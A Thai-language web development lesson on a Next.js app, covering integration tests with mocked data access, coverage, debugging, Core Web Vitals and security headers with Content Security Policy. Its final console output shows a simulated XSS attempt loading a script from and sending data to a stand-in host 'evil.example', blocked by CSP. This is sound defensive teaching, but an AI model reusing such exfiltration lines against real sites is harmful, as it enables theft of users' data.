                    <strong>Integration Test</strong> ทดสอบหลายส่วนที่ทำงานร่วมกัน Route Handler ของ Next.js เป็นฟังก์ชันที่รับ <code class="inline-code">Request</code> และคืน <code class="inline-code">Response</code> (เรื่องที่ 7.4) จึงเรียกในเทสต์ได้ตรง ๆ โดยไม่ต้องเปิดเซิร์ฟเวอร์ ส่วน DAL ที่เรียก Score API ถูกแทนที่ทั้งไฟล์ด้วย <code class="inline-code">vi.mock("@/lib/students", ...)</code> ทำให้ทดสอบกรณี 404 และ API ล่มได้ทันที ตัวอย่างต่อไปนี้จำลองแนวคิดเดียวกัน: Route Handler ตัวจริงจากหน่วยที่ 7 รับ DAL ปลอมที่สลับพฤติกรรมได้ และรันกับ Score API จำลองเพื่อเปรียบเทียบกับของจริง:
                </p>
<div class="code-window" data-run-ts data-mock-api>
    <div class="code-header">
        <span class="code-lang">TypeScript</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>interface Student { id: number; name: string; score: number }
type GetStudent = (id: number) =&gt; Promise&lt;Student | null&gt;;

// Route Handler ตัวจริงจากหน่วยที่ 7 (รับ DAL เป็นพารามิเตอร์เพื่อให้สลับเป็นของปลอมได้)
function makeGET(getStudent: GetStudent) {
  return async function GET(_req: Request, ctx: { params: Promise&lt;{ id: string }&gt; }) {
    const { id } = await ctx.params;
    const studentId = Number(id);
    if (!Number.isInteger(studentId) || studentId &lt; 1) {
      return Response.json({ message: "รหัสนักศึกษาต้องเป็นจำนวนเต็มบวก" }, { status: 400 });
    }
    try {
      const student = await getStudent(studentId);
      if (!student) return Response.json({ message: `ไม่พบนักศึกษารหัส ${studentId}` }, { status: 404 });
      return Response.json(student);
    } catch {
      return Response.json({ message: "ระบบคะแนนไม่พร้อมใช้งานชั่วคราว" }, { status: 502 });
    }
  };
}

// DAL จริง: เรียก Score API (จำลอง) ผ่าน HTTP
const realDal: GetStudent = async (id) =&gt; {
  const res = await fetch(`http://localhost:4000/api/students/${id}`);
  if (res.status === 404) return null;
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return res.json();
};
// DAL ปลอม 3 แบบ: ไม่มีการเรียกเครือข่ายเลย ผลแน่นอนทุกครั้ง
const found: GetStudent = async (id) =&gt; ({ id, name: "นักศึกษาทดสอบ", score: 77 });
const missing: GetStudent = async () =&gt; null;
const down: GetStudent = async () =&gt; {
  throw new Error("connect ECONNREFUSED 10.0.0.5:4000");
};

async function call(dal: GetStudent, id: string) {
  const res = await makeGET(dal)(new Request(`http://localhost:3000/api/students/${id}`), { params: Promise.resolve({ id }) });
  return `${res.status} ${JSON.stringify(await res.json())}`;
}

console.log("DAL จริง  id=2   →", await call(realDal, "2"));
console.log("Mock พบ   id=2   →", await call(found, "2"));
console.log("Mock ไม่พบ id=999 →", await call(missing, "999"));
console.log("Mock ล่ม  id=1   →", await call(down, "1"));
console.log("รหัสผิด   id=abc →", await call(found, "abc"));</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) สังเกตว่าบรรทัด 🌐 มีเพียงครั้งเดียว (DAL จริง) ส่วน Mock ไม่เรียกเครือข่ายเลย (2) กรณี "ล่ม" ได้ 502 และข้อความไม่มีคำว่า ECONNREFUSED หรือ IP ภายใน ซึ่งเทสต์จริงตรวจด้วย <code class="inline-code">not.toContain("ECONNREFUSED")</code> (3) ลองเปลี่ยน catch ให้คืน <code class="inline-code">(err as Error).message</code> แล้วดูว่าข้อมูลภายในรั่วออกไปอย่างไร</div>
                <p>
                    <strong>Code Coverage</strong> คือสัดส่วนของโค้ดที่ถูกรันระหว่างเทสต์ วัดได้ 4 แบบ: Statements, Branches (ทุกทางของ if/?:), Functions และ Lines คำสั่ง <code class="inline-code">vitest run --coverage</code> สร้างทั้งตารางในเทอร์มินัลและรายงาน HTML (รูปที่ 8.2) ที่คลิกดูได้ว่าบรรทัดใดยังไม่ถูกทดสอบ ข้อควรระวัง: <strong>Coverage สูงไม่ได้แปลว่าไม่มีบั๊ก</strong> เพราะบอกเพียงว่าโค้ดถูกรัน ไม่ได้บอกว่าตรวจผลถูกต้อง แต่ Coverage ต่ำบอกแน่นอนว่ามีโค้ดที่ไม่เคยถูกทดสอบเลย ทีมส่วนใหญ่จึงกำหนดเกณฑ์กับ <strong>โค้ดใหม่</strong> เช่น 80% (เรื่องที่ 8.9) แทนการบังคับทั้งโปรเจกต์
                </p>
                <div class="image-container">
                    <div>
                        <figure class="custom-image-box" style="max-width: 860px;">
                            <img src="img/unit8-coverage.png" alt="ภาพหน้าจอรายงาน Coverage แบบ HTML ของ Vitest แสดงภาพรวม 32.82 เปอร์เซ็นต์ของ Statements โฟลเดอร์ app/api/students/[id] ได้ 100 เปอร์เซ็นต์เป็นแถบสีเขียว ส่วน lib ได้ 43.15 เปอร์เซ็นต์ และ app/components ได้ 0 เปอร์เซ็นต์" class="responsive-img">
                            <figcaption class="image-caption">
                                <strong>รูปที่ 8.2:</strong> รายงาน Coverage (coverage/lcov-report/index.html) ของโปรเจกต์หลังปฏิบัติการ: Route Handler ที่มีเทสต์ได้ 100% ส่วนคอมโพเนนต์ส่วนใหญ่ยังไม่มีเทสต์
                                <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพหน้าจอจากการรันโค้ดตัวอย่างจริง</span>
                            </figcaption>
                        </figure>
                    </div>
                </div>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://testing-library.com/docs/queries/about/#priority" target="_blank" rel="noopener">Testing Library — Which query should I use?</a> · <a href="https://vitest.dev/api/vi.html#vi-mock" target="_blank" rel="noopener">Vitest — vi.mock</a> · <a href="https://vitest.dev/guide/coverage.html" target="_blank" rel="noopener">Vitest — Coverage</a></p>

                <!-- ===================== 8.4 ===================== -->
                <h4 class="topic-title" id="topic-8-4">เรื่องที่ 8.4: การแก้จุดบกพร่อง (Debugging) — DevTools, Log ฝั่งเซิร์ฟเวอร์ และ Breakpoint</h4>
                <p>
                    เมื่อเทสต์ล้มหรือผู้ใช้แจ้งปัญหา ขั้นตอนการแก้จุดบกพร่องที่เป็นระบบคือ <strong>(1) ทำให้เกิดซ้ำได้ (Reproduce) (2) แคบขอบเขตว่าปัญหาอยู่ฝั่งใด (3) หาสาเหตุด้วยหลักฐาน (4) แก้และเขียนเทสต์กันไม่ให้กลับมา</strong> แอป Next.js มีโค้ด 2 ฝั่ง เครื่องมือจึงต่างกัน:
                </p>
                <table class="grading-table" style="margin: 15px 0;">
                    <tr><th width="22%">ปัญหาอยู่ที่</th><th width="38%">ดูที่ไหน</th><th>เครื่องมือ</th></tr>
                    <tr><td>Client Component</td><td>เบราว์เซอร์ (F12)</td><td><strong>Console</strong> (Error, console.log), <strong>Sources</strong> (Breakpoint ทีละบรรทัด), <strong>React DevTools</strong> (Props และ State ของคอมโพเนนต์)</td></tr>
                    <tr><td>การสื่อสาร</td><td>แท็บ <strong>Network</strong></td><td>URL, Status Code, Header, Body ของทุกคำขอ รวมถึง POST ของ Server Action</td></tr>
                    <tr><td>Server Component, Route Handler, Server Action</td><td><strong>เทอร์มินัลของเซิร์ฟเวอร์</strong> ไม่ใช่ Console ของเบราว์เซอร์</td><td><code>docker compose logs -f app</code> หรือ <code>next dev --inspect</code> แล้วเปิด <code>chrome://inspect</code></td></tr>
                    <tr><td>Score API</td><td>Log ของ Express</td><td><code>docker compose logs -f api</code> (มี Middleware บันทึกทุกคำขอจากหน่วยที่ 6)</td></tr>
                </table>
                <p>
                    นอกจาก <code class="inline-code">console.log</code> ยังมี <code class="inline-code">console.table</code> (แสดงอาร์เรย์เป็นตาราง), <code class="inline-code">console.assert</code> (แสดงเฉพาะเมื่อเงื่อนไขเป็นเท็จ) และ <code class="inline-code">console.time</code> (จับเวลา) ส่วนคำสั่ง <code class="inline-code">debugger;</code> ทำให้เบราว์เซอร์หยุดที่บรรทัดนั้นเมื่อเปิด DevTools อยู่ ตัวอย่างนี้เป็นบั๊กที่พบบ่อยจริง: ข้อมูลจาก <code class="inline-code">JSON.parse</code> เป็น <code class="inline-code">any</code> TypeScript จึงช่วยไม่ได้ ค่าเฉลี่ยออกมาผิดแบบไม่มี Error ใด ๆ:
                </p>
<div class="code-window" data-run-ts>
    <div class="code-header">
        <span class="code-lang">TypeScript</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>// ข้อมูลจากไฟล์ CSV ที่ครูนำเข้า: คนหนึ่งคะแนนถูกบันทึกเป็นข้อความ
const raw = '[{"name":"สมชาย","score":85},{"name":"สมหญิง","score":"92"},{"name":"ชูใจ","score":88}]';
const students = JSON.parse(raw); // any: TypeScript ไม่ตรวจอะไรเลยหลังจากนี้

function average(list: { score: number }[]) {
  const total = list.reduce((sum, s) =&gt; sum + s.score, 0);
  return total / list.length;
}
console.log("ค่าเฉลี่ย:", average(students)); // คาดว่า 88.33 แต่ได้อะไร?

// ขั้นที่ 1: ดูข้อมูลจริงเป็นตาราง สังเกตคอลัมน์ type
console.table(students.map((s: { name: string; score: unknown }) =&gt; ({ name: s.name, score: s.score, type: typeof s.score })));

// ขั้นที่ 2: ไล่ดูค่าระหว่างทางของ reduce ทีละรอบ
students.reduce((sum: number, s: { score: number }) =&gt; {
  const next = sum + s.score;
  console.log(`  ${JSON.stringify(sum)} + ${JSON.stringify(s.score)} = ${JSON.stringify(next)}`);
  return next;
}, 0);

// ขั้นที่ 3: ตั้งสมมติฐานแล้วตรวจ (ใน DevTools ใช้ console.assert(เงื่อนไข, ข้อความ) ได้ผลแบบเดียวกัน)
for (const s of students) if (typeof s.score !== "number") console.warn(`Assertion failed: score ของ ${s.name} ไม่ใช่ตัวเลข`);</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) ดูผลขั้นที่ 2: <code class="inline-code">85 + "92"</code> กลายเป็นข้อความ <code class="inline-code">"8592"</code> แล้วต่อกันไปเรื่อย ๆ (2) แก้ด้วยการตรวจข้อมูลตอนรับเข้า เช่น <code class="inline-code">score: Number(s.score)</code> หรือใช้ <code class="inline-code">parseStudentInput</code> แบบหน่วยที่ 7 (3) เพิ่มบรรทัด <code class="inline-code">debugger;</code> ในฟังก์ชัน average แล้วกด F12 ก่อนรัน เบราว์เซอร์จะหยุดให้ดูค่าของตัวแปรทีละตัว</div>
                <p>
                    การ Debug โค้ดฝั่งเซิร์ฟเวอร์ด้วย Breakpoint: เอกสารของ Next.js ให้รัน <code class="inline-code">npm run dev -- --inspect</code> แล้วเปิด <code class="inline-code">chrome://inspect</code> ในเบราว์เซอร์ตระกูล Chromium กด <strong>inspect</strong> จะได้หน้าต่าง DevTools ของเซิร์ฟเวอร์ Node.js ถ้ารันใน Docker ต้องใช้ <code class="inline-code">--inspect=0.0.0.0</code> และเปิดพอร์ต 9229 ข้อควรระวัง: <strong>พอร์ต Debugger สั่งรันโค้ดใดก็ได้บนเซิร์ฟเวอร์</strong> ห้ามเปิดบนเครื่องที่เข้าถึงจากภายนอกได้ และห้ามใช้ใน Production สำหรับงานส่วนใหญ่ในหน่วยนี้ Log ใน <code class="inline-code">docker compose logs -f app</code> ร่วมกับ DevTools ของเบราว์เซอร์ก็เพียงพอ
                </p>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://nextjs.org/docs/app/guides/debugging" target="_blank" rel="noopener">Next.js — Debugging</a> · <a href="https://developer.chrome.com/docs/devtools/javascript" target="_blank" rel="noopener">Chrome DevTools — Debug JavaScript</a> · <a href="https://developer.mozilla.org/en-US/docs/Web/API/console" target="_blank" rel="noopener">MDN — console</a> · <a href="https://react.dev/learn/react-developer-tools" target="_blank" rel="noopener">React Developer Tools</a></p>

                <!-- ===================== 8.5 ===================== -->
                <h4 class="topic-title" id="topic-8-5">เรื่องที่ 8.5: การวัดประสิทธิภาพ — Core Web Vitals และ Lighthouse</h4>
                <p>
                    "เว็บเร็ว" วัดจากมุมของผู้ใช้ Google กำหนด <strong>Core Web Vitals</strong> 3 ตัวชี้วัดที่สะท้อนประสบการณ์จริง (รูปที่ 8.3): <strong>LCP</strong> เนื้อหาหลักแสดงเสร็จเร็วแค่ไหน, <strong>INP</strong> คลิกหรือพิมพ์แล้วหน้าจอตอบสนองเร็วแค่ไหน และ <strong>CLS</strong> เนื้อหาเลื่อนกระโดดระหว่างโหลดมากแค่ไหน (เช่น กำลังจะกดปุ่มแล้วปุ่มเลื่อนลงจนกดโดนอย่างอื่น) ค่า CLS คิดจากสัดส่วนพื้นที่หน้าจอที่ขยับ คูณระยะที่ขยับ ไม่มีหน่วย
                </p>
                <div class="image-container">
                    <div>
                        <figure class="custom-image-box" style="max-width: 860px;">
                            <img src="img/unit8-webvitals.svg" alt="แผนภาพเกณฑ์ Core Web Vitals: LCP ดีไม่เกิน 2.5 วินาที แย่เกิน 4 วินาที, INP ดีไม่เกิน 200 มิลลิวินาที แย่เกิน 500, CLS ดีไม่เกิน 0.1 แย่เกิน 0.25 พร้อมผลในปฏิบัติการ LCP 0.66 วินาที และ CLS ก่อนแก้ 0.179 หลังแก้ 0.061" class="responsive-img">
                            <figcaption class="image-caption">
                                <strong>รูปที่ 8.3:</strong> เกณฑ์ของ Core Web Vitals และผลที่วัดได้จริงจากหน้า /students ในปฏิบัติการ
                                <span class="image-source">🔗 แหล่งอ้างอิงภาพ: ภาพประกอบจัดทำขึ้นสำหรับบทเรียนนี้ (เกณฑ์จาก web.dev)</span>
                            </figcaption>
                        </figure>
                    </div>
                </div>
                <p>
                    เครื่องมือวัดมี 2 แบบ: <strong>Lab Data</strong> วัดในสภาพแวดล้อมที่ควบคุม เช่น <strong>Lighthouse</strong> ที่อยู่ใน Chrome DevTools อยู่แล้ว (F12 → แท็บ Lighthouse → เลือก Mode Navigation, Device Mobile หรือ Desktop → Analyze page load) ได้คะแนน 0–100 ใน 4 หมวด: Performance, Accessibility, Best Practices และ SEO พร้อมรายการที่ควรแก้ และ <strong>Field Data</strong> วัดจากผู้ใช้จริงด้วย <code class="inline-code">PerformanceObserver</code> ในเบราว์เซอร์ ข้อสำคัญคือ <strong>ต้องวัดกับ Production Build เสมอ</strong> (<code class="inline-code">npm run build && npm run start</code>) เพราะโหมดพัฒนามีโค้ดตรวจสอบเพิ่มและไม่บีบอัดไฟล์ ผลจะช้ากว่าความจริงมาก และควรเปิดหน้าต่าง InPrivate/Incognito เพื่อไม่ให้ส่วนขยายของเบราว์เซอร์รบกวนผล
                </p>
                <p>
                    ในปฏิบัติการ หน้า /students มี CLS 0.179 (ควรปรับปรุง) สาเหตุคือ fallback ของ Suspense เป็นข้อความบรรทัดเดียว แต่ตารางจริงสูงกว่ามาก เมื่อข้อมูลมาถึง Footer จึงถูกดันลง วิธีแก้คือ <strong>จองพื้นที่ล่วงหน้า</strong> ให้ fallback สูงใกล้เคียงของจริง (Skeleton) ตัวอย่างนี้จำลองสถานการณ์เดียวกันและวัด CLS ด้วย PerformanceObserver ของเบราว์เซอร์จริง:
                </p>
<div class="code-window" data-run-ts="react">
    <div class="code-header">
        <span class="code-lang">TSX (React)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>import { useEffect, useState } from "react";

type Shift = PerformanceEntry &amp; { value: number; hadRecentInput: boolean };
const names = ["สมหญิง รักเรียน", "ชูใจ เรียนดี", "สมชาย ใจดี", "ปิติ ชูใจ", "มานี มีนา", "วีระ กล้าหาญ"];

export default function App() {
  const [reserve, setReserve] = useState(false); // จองพื้นที่ให้ fallback หรือไม่
  const [round, setRound] = useState(0);
  const [loaded, setLoaded] = useState(true);
  const [cls, setCls] = useState&lt;string&gt;("กด \"โหลดใหม่\" เพื่อเริ่มวัด");

  // 6 แถว x 33px + ขอบ 2px = 200px (ความสูงที่ Skeleton ต้องจองไว้)
  // จำลองข้อมูลจาก API ที่มาถึงหลังผ่านไป 0.8 วินาที
  useEffect(() =&gt; {
    if (round === 0) return;
    const timer = setTimeout(() =&gt; setLoaded(true), 800);
    return () =&gt; clearTimeout(timer);
  }, [round]);

  // วัด Layout Shift แบบเดียวกับ Lighthouse (ไม่นับการขยับที่เกิดภายใน 0.5 วินาทีหลังผู้ใช้คลิก)
  useEffect(() =&gt; {
    if (round === 0) return;
    if (typeof PerformanceObserver === "undefined" || !PerformanceObserver.supportedEntryTypes?.includes("layout-shift")) {
      setCls("เบราว์เซอร์นี้วัด Layout Shift ไม่ได้ (ลองใช้ Chrome หรือ Edge)");
      return;
    }
    let total = 0;
    setCls(`กำลังวัดรอบที่ ${round}...`);
    const observer = new PerformanceObserver((list) =&gt; {
      for (const entry of list.getEntries() as Shift[]) if (!entry.hadRecentInput) total += entry.value;
      setCls(`CLS รอบที่ ${round} = ${total.toFixed(3)} ${total &lt;= 0.1 ? "✅ ดี" : total &lt;= 0.25 ? "⚠️ ควรปรับปรุง" : "❌ แย่"}`);
    });
    observer.observe({ type: "layout-shift" });
    // ถ้าไม่มีการขยับเลย observer จะไม่ถูกเรียก จึงสรุปผลเองเมื่อครบ 1.5 วินาที
    const done = setTimeout(() =&gt; setCls((c) =&gt; (c.startsWith("กำลังวัด") ? `CLS รอบที่ ${round} = 0.000 ✅ ดี` : c)), 1500);
    return () =&gt; { observer.disconnect(); clearTimeout(done); };
  }, [round]);

  function reload() {
    setLoaded(false);
    setRound((r) =&gt; r + 1);
  }

  return (
    &lt;div style={{ fontFamily: "sans-serif", maxWidth: 420 }}&gt;
      &lt;label style={{ display: "block", marginBottom: 8 }}&gt;
        &lt;input type="checkbox" checked={reserve} onChange={(e) =&gt; setReserve(e.target.checked)} /&gt; จองพื้นที่ให้ fallback (Skeleton)
      &lt;/label&gt;
      &lt;button onClick={reload}&gt;โหลดใหม่&lt;/button&gt;
      &lt;p style={{ fontWeight: "bold" }}&gt;{cls}&lt;/p&gt;
      {loaded ? (
        &lt;ul style={{ margin: 0, padding: 0, listStyle: "none", border: "1px solid #cbd5e1", borderRadius: 8 }}&gt;
          {names.map((n) =&gt; &lt;li key={n} style={{ height: 33, boxSizing: "border-box", padding: "6px 10px", lineHeight: "20px", borderBottom: "1px solid #f1f5f9" }}&gt;{n}&lt;/li&gt;)}
        &lt;/ul&gt;
      ) : reserve ? (
        &lt;div style={{ height: 200, background: "#f1f5f9", borderRadius: 8 }} aria-busy="true" /&gt;
      ) : (
        &lt;p style={{ margin: 0, color: "#64748b" }}&gt;⏳ กำลังโหลด...&lt;/p&gt;
      )}
      &lt;footer style={{ marginTop: 10, padding: 10, background: "#1e293b", color: "#fff", borderRadius: 8 }}&gt;
        Footer — ส่วนล่างของหน้า (สังเกตว่ากระโดดหรือไม่)
      &lt;/footer&gt;
    &lt;/div&gt;
  );
}</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) กด "โหลดใหม่" โดยไม่ติ๊กช่อง จะเห็น Footer กระโดดลงและ CLS มากกว่า 0 (2) ติ๊ก "จองพื้นที่" แล้วกดใหม่ Footer อยู่กับที่ CLS เป็น 0.000 (3) เปลี่ยน <code class="inline-code">height: 200</code> เป็น <code class="inline-code">100</code> แล้วดูว่าจองพื้นที่ไม่พอก็ยังขยับ ค่าในหน้านี้ต่างจากหน้าเว็บจริงได้ เพราะ CLS คิดตามสัดส่วนของหน้าจอทั้งหมด</div>
                <p>เทคนิคลด CLS อื่น ๆ: กำหนด <code class="inline-code">width</code> และ <code class="inline-code">height</code> ให้รูปภาพเสมอ (<code class="inline-code">next/image</code> บังคับอยู่แล้ว), ใช้ <code class="inline-code">next/font</code> ที่ Next.js ปรับขนาดฟอนต์สำรองให้ใกล้ฟอนต์จริง และไม่แทรกแบนเนอร์เหนือเนื้อหาที่แสดงแล้ว ส่วน LCP ปรับด้วยการสร้าง HTML ล่วงหน้า (หน่วยที่ 7) และ INP ปรับด้วยการไม่ทำงานหนักใน Event Handler</p>
                <p class="read-more">📚 อ่านเพิ่มเติม: <a href="https://web.dev/articles/vitals" target="_blank" rel="noopener">web.dev — Web Vitals</a> · <a href="https://web.dev/articles/cls" target="_blank" rel="noopener">Cumulative Layout Shift (CLS)</a> · <a href="https://developer.chrome.com/docs/lighthouse/overview" target="_blank" rel="noopener">Chrome — Lighthouse</a> · <a href="https://nextjs.org/docs/app/guides/analytics" target="_blank" rel="noopener">Next.js — Analytics (useReportWebVitals)</a></p>

                <!-- ===================== 8.6 ===================== -->
                <h4 class="topic-title" id="topic-8-6">เรื่องที่ 8.6: Security Headers และ Content Security Policy (CSP)</h4>
                <p>
                    <strong>Security Headers</strong> คือ HTTP Response Header ที่สั่งให้เบราว์เซอร์เปิดกลไกป้องกันเพิ่มเติม เป็นแนวป้องกันชั้นที่สองที่ทำงานแม้โค้ดของเรามีช่องโหว่ เว็บ Next.js ที่สร้างตามปกติ <strong>ไม่ส่ง Header เหล่านี้เลย</strong> และยังส่ง <code class="inline-code">X-Powered-By: Next.js</code> บอกผู้โจมตีว่าใช้เทคโนโลยีอะไร ซึ่งเป็นสิ่งแรกที่ ZAP พบในปฏิบัติการ
                </p>
                <table class="grading-table" style="margin: 15px 0;">
                    <tr><th width="30%">Header</th><th width="38%">ป้องกันอะไร</th><th>ค่าที่ใช้ในปฏิบัติการ</th></tr>
                    <tr><td><code>Content-Security-Policy</code></td><td>XSS: จำกัดว่าโหลดสคริปต์ รูป ฟอนต์ และส่งข้อมูลไปที่ใดได้บ้าง</td><td><code>default-src 'self'; ...</code> (ดูด้านล่าง)</td></tr>
                    <tr><td><code>X-Frame-Options</code> และ CSP <code>frame-ancestors</code></td><td>Clickjacking: เว็บอื่นฝังหน้าเราใน iframe โปร่งใสแล้วหลอกให้คลิก</td><td><code>DENY</code> และ <code>frame-ancestors 'none'</code></td></tr>
                    <tr><td><code>X-Content-Type-Options</code></td><td>เบราว์เซอร์เดาชนิดไฟล์เอง (MIME Sniffing) จนรันไฟล์ข้อความเป็นสคริปต์</td><td><code>nosniff</code></td></tr>
                    <tr><td><code>Referrer-Policy</code></td><td>URL เต็ม (อาจมีข้อมูลส่วนตัว) รั่วไปยังเว็บอื่นตอนคลิกลิงก์ออก</td><td><code>strict-origin-when-cross-origin</code></td></tr>
                    <tr><td><code>Permissions-Policy</code></td><td>ปิดความสามารถที่ไม่ใช้ เช่น กล้อง ไมโครโฟน ตำแหน่ง</td><td><code>camera=(), microphone=(), geolocation=()</code></td></tr>
                    <tr><td><code>Cross-Origin-Opener-Policy</code>, <code>Cross-Origin-Resource-Policy</code></td><td>แยกหน้าต่างและไฟล์ของเราออกจากเว็บอื่น</td><td><code>same-origin</code></td></tr>
                    <tr><td><code>Strict-Transport-Security</code></td><td>บังคับใช้ HTTPS เสมอ</td><td>ใส่เมื่อขึ้นระบบจริงที่มี HTTPS เท่านั้น</td></tr>
                </table>
                <p>
                    <strong>CSP</strong> ประกอบด้วย Directive หลายตัว เช่น <code class="inline-code">script-src</code> (สคริปต์), <code class="inline-code">connect-src</code> (fetch และ WebSocket), <code class="inline-code">img-src</code> และ <code class="inline-code">default-src</code> ที่ใช้เมื่อไม่ได้กำหนดตัวอื่น ค่า <code class="inline-code">'self'</code> หมายถึง Origin เดียวกับหน้าเว็บ Next.js ใส่ Header ทุกหน้าได้ผ่านฟังก์ชัน <code class="inline-code">headers()</code> ใน next.config.mjs (ไฟล์เต็มอยู่ในปฏิบัติการขั้นตอนที่ 6) เอกสารของ Next.js เสนอ 2 แนวทาง: <strong>แบบ Nonce</strong> สร้างค่าสุ่มใหม่ทุกคำขอใน proxy.ts ทำให้ไม่ต้องใช้ <code class="inline-code">'unsafe-inline'</code> แต่ทุกหน้าต้องเป็น Dynamic และ <strong>ใช้กับ Partial Prerendering ไม่ได้</strong> และ <strong>แบบไม่ใช้ Nonce</strong> ตั้งใน next.config ยังคงความเร็วของหน้าที่สร้างล่วงหน้า แต่ต้องยอมให้ <code class="inline-code">'unsafe-inline'</code> สำหรับสคริปต์ที่ Next.js ฝังในหน้า หน่วยนี้เลือกแบบหลังและบันทึกเป็นการยอมรับความเสี่ยง ตัวอย่างต่อไปนี้ตรวจ Header แบบเดียวกับกฎ Passive Scan ของ ZAP โดยใช้ Header จริงที่ได้ก่อนและหลังแก้ในปฏิบัติการ:
                </p>
<div class="code-window" data-run-ts data-mock-api>
    <div class="code-header">
        <span class="code-lang">TypeScript</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>type Risk = "Informational" | "Low" | "Medium" | "High";
interface Rule { id: number; name: string; risk: Risk; check: (h: Headers) =&gt; boolean } // check คืน true = พบปัญหา

// กฎแบบย่อ 6 ข้อ ใช้รหัสและระดับความเสี่ยงเดียวกับ OWASP ZAP
const rules: Rule[] = [
  { id: 10038, name: "Content Security Policy (CSP) Header Not Set", risk: "Medium", check: (h) =&gt; !h.has("content-security-policy") },
  { id: 10020, name: "Missing Anti-clickjacking Header", risk: "Medium", check: (h) =&gt; !h.has("x-frame-options") &amp;&amp; !(h.get("content-security-policy") ?? "").includes("frame-ancestors") },
  { id: 10055, name: "CSP: script-src unsafe-inline", risk: "Medium", check: (h) =&gt; /script-src[^;]*'unsafe-inline'/.test(h.get("content-security-policy") ?? "") },
  { id: 10021, name: "X-Content-Type-Options Header Missing", risk: "Low", check: (h) =&gt; h.get("x-content-type-options") !== "nosniff" },
  { id: 10037, name: "Server Leaks Information via \"X-Powered-By\"", risk: "Low", check: (h) =&gt; h.has("x-powered-by") },
  { id: 10063, name: "Permissions Policy Header Not Set", risk: "Low", check: (h) =&gt; !h.has("permissions-policy") },
  // ❌ { id: 99999, name: "ทดลองระดับใหม่", risk: "Critical", check: () =&gt; false },
];

function scan(label: string, res: Response) {
  const found = rules.filter((r) =&gt; r.check(res.headers));
  console.log(`== ${label}: WARN ${found.length}, PASS ${rules.length - found.length}`);
  for (const r of found) console.log(`  WARN [${r.id}] ${r.risk.padEnd(6)} ${r.name}`);
}

// Header จริงของหน้า /students ก่อนและหลังแก้ next.config.mjs (ตัดเฉพาะที่เกี่ยวข้อง)
const before = new Response("&lt;html&gt;...&lt;/html&gt;", {
  headers: { "Content-Type": "text/html; charset=utf-8", "X-Powered-By": "Next.js" },
});
const after = new Response("&lt;html&gt;...&lt;/html&gt;", {
  headers: {
    "Content-Type": "text/html; charset=utf-8",
    "Content-Security-Policy": "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'; frame-ancestors 'none'",
    "X-Content-Type-Options": "nosniff",
    "X-Frame-Options": "DENY",
    "Permissions-Policy": "camera=(), microphone=(), geolocation=()",
  },
});
scan("ก่อนแก้", before);
scan("หลังแก้", after);</pre>
</div>
                <div class="try-hint">🔍 <strong>ลองทำ:</strong> (1) ผลหลังแก้เหลือ 10055 ข้อเดียว ตรงกับที่ ZAP จริงรายงาน (2) ลบ <code class="inline-code">'unsafe-inline'</code> ออกจาก script-src ของ after แล้วรันใหม่ คำเตือนหายไป แต่ในเว็บจริงหน้าจะไม่ทำงานเพราะสคริปต์ของ Next.js ถูกบล็อก (3) ลบ <code class="inline-code">//</code> หน้าบรรทัด ❌ จะพบ <code class="inline-code">Type '"Critical"' is not assignable to type 'Risk'.</code></div>
                <p>เมื่อเปิด CSP แล้ว ทดลองแทรกสคริปต์จากเว็บอื่นใน Console ของหน้า /students (จำลองการโจมตี XSS ที่ขโมยข้อมูลไปส่งที่อื่น) เบราว์เซอร์บล็อกทั้งการโหลดสคริปต์ การส่งข้อมูล และการฝัง iframe:</p>
<div class="code-window">
    <div class="code-header">
        <span class="code-lang">Output (Console ของเบราว์เซอร์)</span>
        <button class="copy-icon-btn" onclick="copyCode(this)" title="คัดลอกโค้ด"><svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="9" y="9" width="13" height="13" rx="2" ry="2"></rect><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"></path></svg></button>
    </div>
    <pre>❌ Loading the script 'https://evil.example/steal.js' violates the following Content Security Policy directive: "script-src 'self' 'unsafe-inline'". Note that 'script-src-elem' was not explicitly set, so 'script-src' is used as a fallback. The action has been blocked.
❌ Connecting to 'https://evil.example/collect?c=1' violates the following Content Security Policy directive: "connect-src 'self'". The action has been blocked.
❌ Fetch API cannot load https://evil.example/collect?c=1. Refused to connect because it violates the document's Content Security Policy.
